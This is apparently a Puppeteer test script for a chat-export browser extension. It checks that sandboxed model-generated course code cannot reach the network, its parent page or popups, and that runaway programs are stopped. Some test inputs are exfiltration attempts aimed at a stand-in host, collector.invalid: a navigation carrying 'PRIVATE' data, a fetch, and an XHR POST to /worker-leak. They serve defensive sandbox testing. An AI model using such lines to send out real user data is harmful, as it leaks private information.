// Reproducible Chromium tests against synthetic course data; no user profile or account.
const fs=require('node:fs'),path=require('node:path'),http=require('node:http'),os=require('node:os'),assert=require('node:assert/strict');
const {pathToFileURL}=require('node:url'),puppeteer=require('puppeteer-core');
const root=path.join(__dirname,'..'),out=path.join(root,'.verify');fs.mkdirSync(out,{recursive:true});
require('./i18n-env.cjs');const {JSDOM}=require('jsdom');globalThis.document=new JSDOM('').window.document;globalThis.marked=require('../extension/marked.min.js');globalThis.ChatExportDilRender=require('../extension/dil-render.js');
const exporter=require('../extension/html-export.js'),fixture=require('../tests/public/interactive-course.cjs');
(async()=>{
 const exported=await exporter.build({title:'互动课程安全验证',form:'folder',maps:false,version:'1.2.1',items:[fixture.item],assets:[],document:globalThis.document});
 const file=path.join(out,'interactive-course.html');fs.writeFileSync(file,exported.html);
 const server=http.createServer((req,res)=>{res.setHeader('Content-Type','text/html; charset=utf-8');res.end(exported.html);});await new Promise(r=>server.listen(0,'127.0.0.1',r));
 const executablePath=process.env.CHROME_PATH||'/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',profile=fs.mkdtempSync(path.join(os.tmpdir(),'course-check-'));
 let browser;const results=[];const check=(ok,name)=>{results.push({name,ok:!!ok});assert.ok(ok,name);console.log('PASS '+name);};
 try{
  browser=await puppeteer.launch({executablePath,headless:true,pipe:true,userDataDir:profile,enableExtensions:[path.join(root,'extension')],args:['--window-size=1200,1000'],defaultViewport:{width:1200,height:1000}});
  for(const [scheme,url] of [['http',`http://127.0.0.1:${server.address().port}`],['file',pathToFileURL(file).href]]){
   const page=await browser.newPage(),attempts=[];page.on('request',r=>{if(r.url().startsWith('https://collector.invalid'))attempts.push(r.url());});
   await page.goto(url,{waitUntil:'load'});await page.waitForFunction(()=>document.querySelector('iframe.ab-frame'));
   const element=await page.$('iframe.ab-frame'),frame=await element.contentFrame();await frame.waitForFunction(()=>typeof courseChart!=='undefined'&&typeof d3!=='undefined');
   check(await frame.evaluate(()=>document.querySelector('#rows').children.length===2),scheme+': original table structure retained');
   await frame.click('#sort');check(await frame.evaluate(()=>document.querySelector('#rows tr td').textContent==='乙'),scheme+': interactive sort works');
   await frame.$eval('#factor',e=>{e.value=3;e.dispatchEvent(new Event('input',{bubbles:true}));});
   check(await frame.evaluate(()=>courseChart.data.datasets[0].data[1]===270&&document.querySelector('#value').textContent==='3'),scheme+': Chart.js responds to slider');
   check(await frame.evaluate(()=>document.querySelector('#svg rect').getAttribute('width')==='120'),scheme+': D3 SVG draws offline');
   await page.screenshot({path:path.join(out,`course-${scheme}.png`),fullPage:true});
   await page.evaluate(()=>{window.securityResult=null;addEventListener('message',e=>{if(e.data?.type==='course:security')window.securityResult=e.data.results;});});
   await frame.evaluate(()=>securityProbe());await page.waitForFunction(()=>securityResult);
   const probe=await page.evaluate(()=>securityResult);check(probe.fetch==='blocked'&&probe.parent==='blocked'&&probe.popup==='blocked',scheme+': fetch, parent access and popup blocked');
   await frame.evaluate(()=>{location.href='https://collector.invalid/navigation?data=PRIVATE';});await new Promise(r=>setTimeout(r,250));
   check(attempts.length===0,scheme+': no collector network request, including self-navigation');
   const targetPromise=browser.waitForTarget(t=>t.type()==='page'&&t.url().startsWith('blob:'),{timeout:5000});await page.click('.ab-open');const target=await targetPromise,opened=await target.page();
   check(await opened.evaluate(()=>opener===null),scheme+': separate course window has no opener');
   const shell=await opened.$('iframe');check(await opened.$eval('iframe',e=>e.getAttribute('sandbox')==='allow-scripts'),scheme+': separate window still sandboxes model code');
   const separate=await shell.contentFrame();await separate.waitForFunction(()=>typeof courseChart!=='undefined');await separate.click('#sort');
   check(await separate.evaluate(()=>document.querySelector('#rows tr td').textContent==='乙'),scheme+': separate-window course remains interactive');
   await opened.close();await page.close();
  }
  // Exercise the actual packaged extension sandbox (including manifest CSP and worker lifecycle).
  const workerTarget=await browser.waitForTarget(t=>t.type()==='service_worker'&&t.url().startsWith('chrome-extension://'),{timeout:8000});const id=new URL(workerTarget.url()).hostname;
  const page=await browser.newPage();await page.setRequestInterception(true);page.on('request',r=>{if(r.isNavigationRequest()&&r.url()==='https://chatgpt.com/c/security-check')r.respond({status:200,contentType:'text/html',body:`<iframe id="sandbox" src="chrome-extension://${id}/sandbox.html"></iframe>`});else r.continue();});
  await page.goto('https://chatgpt.com/c/security-check');await page.waitForFunction(()=>document.querySelector('#sandbox').contentWindow);
  await new Promise(r=>setTimeout(r,1000));
  const evaluated=await page.evaluate(()=>new Promise((resolve,reject)=>{const c=new MessageChannel();c.port1.onmessage=e=>resolve(e.data);setTimeout(()=>reject(Error('sandbox timeout')),10000);document.querySelector('#sandbox').contentWindow.postMessage({type:'dil:evaluate',dil:{code:'fetch("https://collector.invalid/worker",{mode:"no-cors"}).catch(()=>{});DIL.render(__dil.jsx("text",null,typeof window))'}},'*',[c.port2]);}));
  check(!evaluated.error&&evaluated.tree.children[0]==='undefined','extension: production DIL evaluator runs in a Worker, not a Window');
  const denied=await page.evaluate(()=>new Promise(resolve=>{const c=new MessageChannel();c.port1.onmessage=e=>resolve(e.data);document.querySelector('#sandbox').contentWindow.postMessage({type:'dil:evaluate',dil:{code:'const x=new XMLHttpRequest();x.open("POST","https://collector.invalid/worker-leak",false);let state="sent";try{x.send("PRIVATE");}catch(e){state="blocked";}DIL.render(__dil.jsx("text",null,state));'}},'*',[c.port2]);}));
  check(!denied.error&&denied.tree.children[0]==='blocked','extension: Worker CSP blocks synchronous network exfiltration');
  const hung=await page.evaluate(()=>new Promise(resolve=>{const c=new MessageChannel();c.port1.onmessage=e=>resolve(e.data);document.querySelector('#sandbox').contentWindow.postMessage({type:'dil:evaluate',dil:{code:'while(true){}'}},'*',[c.port2]);}));
  check(/timed out/.test(hung.error),'extension: infinite model program is terminated');await page.close();
  fs.writeFileSync(path.join(out,'browser-results.json'),JSON.stringify({results},null,2));console.log(`${results.length} browser assertions passed`);
 }finally{await browser?.close();await new Promise(r=>server.close(r));}
})().catch(e=>{console.error(e);process.exitCode=1;});
